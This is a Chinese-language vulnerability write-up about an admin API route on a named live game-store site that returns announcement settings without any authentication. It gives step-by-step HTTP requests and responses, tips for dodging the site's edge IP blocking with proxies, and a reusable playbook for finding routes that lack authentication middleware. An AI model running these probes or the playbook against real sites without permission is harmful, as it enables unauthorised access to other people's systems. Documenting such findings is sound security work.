# hsagamestore /api/admin/get_global_alert：后台命名空间路由漏挂全站 X-API-Key 鉴权中间件

## 结论一句话

`GET /api/admin/get_global_alert` 在**完全无凭据**（无 Cookie、无 Authorization、无
`X-Telegram-Init-Data`，连全站统一的 `X-API-Key` 都不带）时返回 `200` 与真实公告配置；
而同批同命名空间的其它 admin 路由仍被 `Admin only` 判定拦下 —— 这是**单条路由漏挂全站
鉴权中间件**，不是整个命名空间开放，也不是 WAF/网关统一伪造的 200。

影响止于「后台路由存在性 + 三个公告开关字段」，GET 只读、无写面，定 **medium**，
不按数据泄露定级。

## 前置条件

- 目标公网可达（本环境直连会被边缘判封，需经可用出口/代理；python requests 建议显式
  指定代理，curl 视出口情况决定是否 `--noproxy '*'`）。
- **无需任何凭据**：不需要账号、不需要会话、不需要前端公开的 `X-API-Key`。
- 读取到的公告配置随业务状态变化，不要把 `status=off` 当固定值校验。

## 复现（五步，缺一步就无法归因）

```bash
H=https://hsagamestore.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
```

### 步骤 0：基线（排除边缘兜底 200）

```http
GET /api/zz-nope-99887 HTTP/1.1
Host: hsagamestore.com
User-Agent: <UA>
```

```http
HTTP/1.1 404
{"detail":"Not Found"}                         (22B)
```

不存在的路径必须回 404。若随机路径也是 200，说明拿到的 200 是网关/SPA 兜底，
后续所有结论作废。

### 步骤 1：主判据 —— 零凭据读 admin 命名空间

```http
GET /api/admin/get_global_alert HTTP/1.1
Host: hsagamestore.com
User-Agent: <UA>
（不发送 X-API-Key / Authorization / Cookie / X-Telegram-Init-Data）
```

```http
HTTP/1.1 200
{"success":true,"status":"off","message":"","show_count":"always"}      (66B)
```

**判据**：不带头就出业务信封 `success:true` + 真实配置字段 ⇒ 该路由未执行全站 key 校验。

### 步骤 2：带 key 重放，响应应逐字节相同

```http
GET /api/admin/get_global_alert HTTP/1.1
Host: hsagamestore.com
X-API-Key: <从主包 /simg/w2/web2.app.<hash>.js 现取的 64 位 hex>
User-Agent: <UA>
```

```http
HTTP/1.1 200
{"success":true,"status":"off","message":"","show_count":"always"}      (66B，与步骤 1 逐字节相同)
```

**判据**：带与不带 key 完全一致 ⇒ key 未参与该路由的鉴权判定（不是"包里没带对"导致误判）。

### 步骤 3：方法约束（证明只读）

```http
OPTIONS /api/admin/get_global_alert HTTP/1.1
Host: hsagamestore.com
X-API-Key: <K>
```

```http
HTTP/1.1 405
Allow: GET
{"detail":"Method Not Allowed"}               (31B)
```

`POST` 同路径同为 `405 / Allow: GET`。⇒ 该路由只注册了 GET，**不存在写面**，
本项不产生状态变更风险，也意味着别把它写成"可改公告"。

### 步骤 4：同命名空间对照组（证明单点漏判）

同一批次、同一 key 下：

```text
403/40B {"success":false,"message":"Admin only"}   → /api/admin/orders-feed
403     {"success":false,"message":"Admin only"}   → /api/admin/finance、/api/admin/deposits/pending、
                                                     /api/admin/deposits/slip/1、/api/admin/orders/stuck、
                                                     /api/admin/events、/api/admin/order-provider
403/18B {"detail":"admin"}                          → /api/admin/sancay/search
200/39B {"success":false,"message":"Not Admin"}     → /api/admin/web_dashboard、/api/admin/all_history、
                                                     /api/admin/price_list、/api/admin/broadcast_status
200/40B {"success":false,"message":"Admin only"}    → /api/admin/x2/game/1、/api/admin/game-src
```

**判据**：同命名空间普遍保留 admin 判定，唯 `get_global_alert` 连 key 都不验
⇒ 单点路由漏挂中间件（配置/装饰器遗漏），非命名空间策略如此。

> 注意区分响应形态：`{"success":false,"message":"Admin only"}`（200 或 403）与
> `{"detail":"admin"}` 都表示"到达了业务层但有角色门"，与"根本没到中间件层"不同。
> 判定漏挂的唯一硬证据是**不带头仍是 200 且返回 success:true 的真实数据**。

## 三态判据表

| 请求 | 期望 | 含义 |
|---|---|---|
| 无头 GET /api/zz-nope-99887 | 404 / 22B | 基线：不存在路径不兜底 |
| 无头 GET /api/admin/get_global_alert | 200 / 66B success:true | **命中：中间件漏挂** |
| 带头 GET 同路径 | 与上一行逐字节相同 | key 未参与判定 |
| OPTIONS / POST 同路径 | 405 + `Allow: GET` | 只读，无写面 |
| 带头 GET /api/admin/orders-feed | 403 `Admin only` | 单点漏判而非命名空间开放 |
| 无头 GET /api/admin/get_global_alert → 403 `Invalid Authorization.` | — | 已回补中间件，漏判不成立 |

## 证伪条件（任一成立则本条不成立）

1. 不带 `X-API-Key` 时该路由返回 `403 {"detail":"Access Denied. Invalid Authorization."}`
   （全站中间件生效）→ 漏判不存在。实测无 key 也是 `200 / 66B`。
2. 同刻随机路径也返回 200（说明是 WAF/网关统一伪造）→ 200 不可信。实测随机路径 `404 / 22B`，排除。
3. 带与不带 key 响应不同（说明 key 参与判定）→ 实测两次逐字节相同，排除。
4. 响应体是 SPA HTML 或 `{"detail":"Not Found"}` 的 200 变体 → 是前端回落，不是路由命中。

## 常见失败原因

- `404 / 22B`：路由已下线或改名前缀 → 重新从前端 bundle 里枚举 `/api/` 字面量。
- `403 Invalid Authorization`：目标已把该路由纳回全站 key 中间件 → 本条已失效。
- 拿到 `nginx HTML 403 / 162B`：出口 IP 被边缘封禁，换出口/代理后重跑基线。
- 200 但 body 是 HTML：命中的是 SPA fallback，检查 `Content-Type` 与 body 首字符。
- 只看 HTTP 200 就下结论：必须核对 body 是不是业务信封、字段是否为真实配置。

## 影响边界（写报告时别夸大）

- 得到：后台命名空间路由清单的一手证据（哪些有角色门、哪种门形态）、公告开关三字段。
- 未得到：订单、入金回单、财务聚合、key 列表等 —— 该路由只回 `status / message / show_count`。
- 无写面（405 + `Allow: GET`），不存在"改公告/钓鱼"的升级路径。
- 定级：**medium**（内部/后台路由绕过全站鉴权中间件）；若后续发现同族路由
  （同样漏挂 key 且返回业务数据），应按返回字段的实际敏感度重新定级。

## 可复用打法（同类目标通用）

1. 从前端主包/`/admin_panel` 等入口收集全部 `/api/...` 字面量，按前缀归组（admin、vpn、dlx、telegram…）。
2. 对每条路由发 **无头** 请求，记录 `code / size / body 形态`。
3. 再发 **带头**（公开 API key / 任意会话）请求，与无头结果逐字节 diff。
4. 取交集：`无头 200 + body 含业务字段 + 与带头一致` → 漏挂中间件。
5. 每条都必须配一条**同命名空间仍被拦**的对照，否则无法区分"单点漏判"与"整个前缀本来就不设门"。
6. 只读面用 `OPTIONS` 取 `Allow` 头确认方法集，避免把只读漏判写成写面。

## 关联条目

- `hsagamestore-public-apikey-coupon-ticker-unauth`：全站 `X-API-Key` 的来源与更大数据面（公开 key 可读的匿名业务数据）。
- `hsagamestore-admin-panel-anon-key-contract-initdata-verified`：`/admin_panel` 后台页与 initData 三头契约（initData 真验签，自签已证否）。
- `hsagamestore-vpn-gb-redeem-missing-auth`：同站另一处端点级身份校验缺失（`/api/vpn/gb_redeem`）。

## 备注

- 本轮为 python 即时请求，未取得可核实的 traffic_id；原始逐条记录
  `matrix.jsonl`（tag=ADMIN-alert-NOKEY / ADMIN-alert-WITHKEY / BL-404-2）按本文命令可直接复现。
- 正文中的 key 一律以 `<K>` 占位：该 key 是前端公开常量、随构建轮换，复现时现取，勿抄死值。